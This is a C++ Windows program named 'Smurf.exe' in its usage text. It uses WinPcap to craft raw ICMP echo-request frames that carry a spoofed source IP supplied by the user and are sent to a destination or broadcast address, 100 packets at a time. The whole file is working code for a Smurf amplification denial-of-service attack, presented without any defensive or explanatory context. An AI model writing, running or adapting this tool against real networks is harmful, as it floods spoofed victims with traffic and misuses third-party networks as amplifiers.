#include <pcap.h>
#include <winsock2.h>
#include <ws2tcpip.h>
#include <windows.h>
#include <iphlpapi.h>
#include <cstdio>
#include <cstdlib>
#include <cstring>
#include <string>
#include <iostream>

#pragma comment(lib, "Ws2_32.lib")
#pragma comment(lib, "Iphlpapi.lib")
#pragma comment(lib, "wpcap.lib")

#pragma pack(push, 1)
struct ethhdr {
    unsigned char dst[6];
    unsigned char src[6];
    unsigned short ethertype;
};

struct ipv4hdr {
    unsigned char ver_ihl;
    unsigned char tos;
    unsigned short tot_len;
    unsigned short id;
    unsigned short frag_off;
    unsigned char ttl;
    unsigned char protocol;
    unsigned short check;
    unsigned int saddr;
    unsigned int daddr;
};

struct icmphdr {
    unsigned char type;
    unsigned char code;
    unsigned short checksum;
    unsigned short id;
    unsigned short seq;
};
#pragma pack(pop)

static unsigned short ip_checksum(unsigned short* buffer, int size) {
    unsigned long cksum = 0;
    while (size > 1) { cksum += *buffer++; size -= 2; }
    if (size) cksum += *(unsigned char*)buffer;
    cksum = (cksum >> 16) + (cksum & 0xFFFF);
    cksum += (cksum >> 16);
    return (unsigned short)(~cksum);
}

static bool extract_guid_from_pcap_name(const char* name, std::string& guid_with_braces) {
    const char* p1 = strchr(name, '{');
    const char* p2 = strchr(name, '}');
    if (!p1 || !p2 || p2 <= p1) return false;
    guid_with_braces.assign(p1, p2 - p1 + 1);
    return true;
}

static bool find_adapter_by_guid(const std::string& guid_with_braces, IP_ADAPTER_ADDRESSES** out) {
    ULONG sz = 0;
    GetAdaptersAddresses(AF_UNSPEC, GAA_FLAG_INCLUDE_PREFIX, nullptr, nullptr, &sz);
    IP_ADAPTER_ADDRESSES* buf = (IP_ADAPTER_ADDRESSES*)malloc(sz);
    if (!buf) return false;
    if (GetAdaptersAddresses(AF_UNSPEC, GAA_FLAG_INCLUDE_PREFIX, nullptr, buf, &sz) != NO_ERROR) { free(buf); return false; }
    for (IP_ADAPTER_ADDRESSES* a = buf; a; a = a->Next) {
        if (a->AdapterName && _stricmp(a->AdapterName, guid_with_braces.c_str()) == 0) { *out = a; return true; }
    }
    free(buf);
    return false;
}

static bool get_mac_and_ipv4(IP_ADAPTER_ADDRESSES* a, unsigned char mac[6], unsigned int* ipv4_out) {
    if (!a) return false;
    if (a->PhysicalAddressLength >= 6) {
        memcpy(mac, a->PhysicalAddress, 6);
    }
    else {
        return false;
    }
    unsigned int ip = 0;
    for (IP_ADAPTER_UNICAST_ADDRESS* u = a->FirstUnicastAddress; u; u = u->Next) {
        if (u->Address.lpSockaddr && u->Address.lpSockaddr->sa_family == AF_INET) {
            sockaddr_in* sin = (sockaddr_in*)u->Address.lpSockaddr;
            ip = sin->sin_addr.S_un.S_addr;
            break;
        }
    }
    if (!ip) return false;
    *ipv4_out = ip;
    return true;
}

static bool adapter_has_ipv4(IP_ADAPTER_ADDRESSES* a, unsigned int ip_be) {
    for (IP_ADAPTER_UNICAST_ADDRESS* u = a->FirstUnicastAddress; u; u = u->Next) {
        if (u->Address.lpSockaddr && u->Address.lpSockaddr->sa_family == AF_INET) {
            sockaddr_in* sin = (sockaddr_in*)u->Address.lpSockaddr;
            if (sin->sin_addr.S_un.S_addr == ip_be) return true;
        }
    }
    return false;
}

int main(int argc, char** argv) {
    if (argc < 3) {
        std::cout << "Usage:" << std::endl;
        std::cout << "   Smurf.exe <source IP> <destination IP/broadcast IP>" << std::endl;
        return 1;
    }

    const char* src_ip_str = argv[1];
    const char* dst_ip_str = argv[2];

    WSADATA wsa;
    if (WSAStartup(MAKEWORD(2, 2), &wsa) != 0) return 2;

    pcap_if_t* alldevs = nullptr;
    char errbuf[PCAP_ERRBUF_SIZE] = { 0 };
    if (pcap_findalldevs(&alldevs, errbuf) == -1 || !alldevs) { WSACleanup(); return 3; }

    pcap_if_t* dev = nullptr;
    for (pcap_if_t* d = alldevs; d; d = d->next) {
        if (!d->name) continue;
        std::string n = d->name;
        std::string desc = d->description ? d->description : "";

        if (desc != "") {
            dev = d;
            break;
        }
    }
    if (!dev) { pcap_freealldevs(alldevs); WSACleanup(); return 4; }

    pcap_t* handle = pcap_open_live(dev->name, 1518, 1, 10, errbuf);
    if (!handle) { pcap_freealldevs(alldevs); WSACleanup(); return 5; }

    std::string guid;
    if (!extract_guid_from_pcap_name(dev->name, guid)) { pcap_close(handle); pcap_freealldevs(alldevs); WSACleanup(); return 6; }

    ULONG sz = 0;
    GetAdaptersAddresses(AF_UNSPEC, GAA_FLAG_INCLUDE_PREFIX, nullptr, nullptr, &sz);
    IP_ADAPTER_ADDRESSES* buf = (IP_ADAPTER_ADDRESSES*)malloc(sz);
    if (!buf) { pcap_close(handle); pcap_freealldevs(alldevs); WSACleanup(); return 7; }
    if (GetAdaptersAddresses(AF_UNSPEC, GAA_FLAG_INCLUDE_PREFIX, nullptr, buf, &sz) != NO_ERROR) { free(buf); pcap_close(handle); pcap_freealldevs(alldevs); WSACleanup(); return 8; }

    IP_ADAPTER_ADDRESSES* match = nullptr;
    for (IP_ADAPTER_ADDRESSES* a = buf; a; a = a->Next) {
        if (a->AdapterName && _stricmp(a->AdapterName, guid.c_str()) == 0) { match = a; break; }
    }
    if (!match) { free(buf); pcap_close(handle); pcap_freealldevs(alldevs); WSACleanup(); return 9; }

    unsigned char src_mac[6];
    unsigned int adapter_ip_be = 0;
    if (!get_mac_and_ipv4(match, src_mac, &adapter_ip_be)) {
        free(buf);
        pcap_close(handle);
        pcap_freealldevs(alldevs);
        WSACleanup();

        return 10;
    }

    unsigned int src_ip_be = 0, dst_ip_be = 0;
    inet_pton(AF_INET, src_ip_str, &src_ip_be);
    inet_pton(AF_INET, dst_ip_str, &dst_ip_be);
    if (!src_ip_be || !dst_ip_be) { free(buf); pcap_close(handle); pcap_freealldevs(alldevs); WSACleanup(); return 11; }

    unsigned char pkt[1518];
    memset(pkt, 0, sizeof(pkt));

    ethhdr* eth = (ethhdr*)pkt;
    memset(eth->dst, 0xFF, 6); // this has to be set to 0xFFFFFFFF to send to broadcast
    memcpy(eth->src, src_mac, 6);
    eth->ethertype = htons(0x0800);

    ipv4hdr* ip = (ipv4hdr*)(pkt + sizeof(ethhdr));
    ip->ver_ihl = (unsigned char)((4 << 4) | 5);
    ip->tos = 0;
    unsigned short payload_len = 32;
    unsigned short ip_len = (unsigned short)(sizeof(ipv4hdr) + sizeof(icmphdr) + payload_len);
    ip->tot_len = htons(ip_len);
    ip->id = htons((unsigned short)GetTickCount());
    ip->frag_off = htons(0);
    ip->ttl = 64;
    ip->protocol = IPPROTO_ICMP;
    ip->check = 0;
    ip->saddr = src_ip_be;
    ip->daddr = dst_ip_be;
    ip->check = ip_checksum((unsigned short*)ip, sizeof(ipv4hdr));

    icmphdr* icmp = (icmphdr*)((unsigned char*)ip + sizeof(ipv4hdr));
    icmp->type = 8;
    icmp->code = 0;
    icmp->id = htons(0x1234);
    icmp->seq = htons(1);
    unsigned char* payload = (unsigned char*)icmp + sizeof(icmphdr);
    for (unsigned short i = 0; i < payload_len; ++i) payload[i] = (unsigned char)(i & 0xFF);
    icmp->checksum = 0;
    icmp->checksum = ip_checksum((unsigned short*)icmp, sizeof(icmphdr) + payload_len);

    size_t frame_len = sizeof(ethhdr) + sizeof(ipv4hdr) + sizeof(icmphdr) + payload_len;

    int packs_sent = 0;
    int total_packs = 0;

    for (int i = 0; i < 100; ++i) {
        if (pcap_sendpacket(handle, (const u_char*)pkt, (int)frame_len) != 0) {
            std::cout << "[!] Failed to send ICMP" << std::endl;
            Sleep(250);
        }
        else {
            Sleep(250);
            packs_sent++;
        }
        total_packs++;
    }

    std::cout << "[+] Sent " << packs_sent << "/" << total_packs << std::endl;

    free(buf);
    pcap_close(handle);
    pcap_freealldevs(alldevs);
    WSACleanup();
    return 0;
}
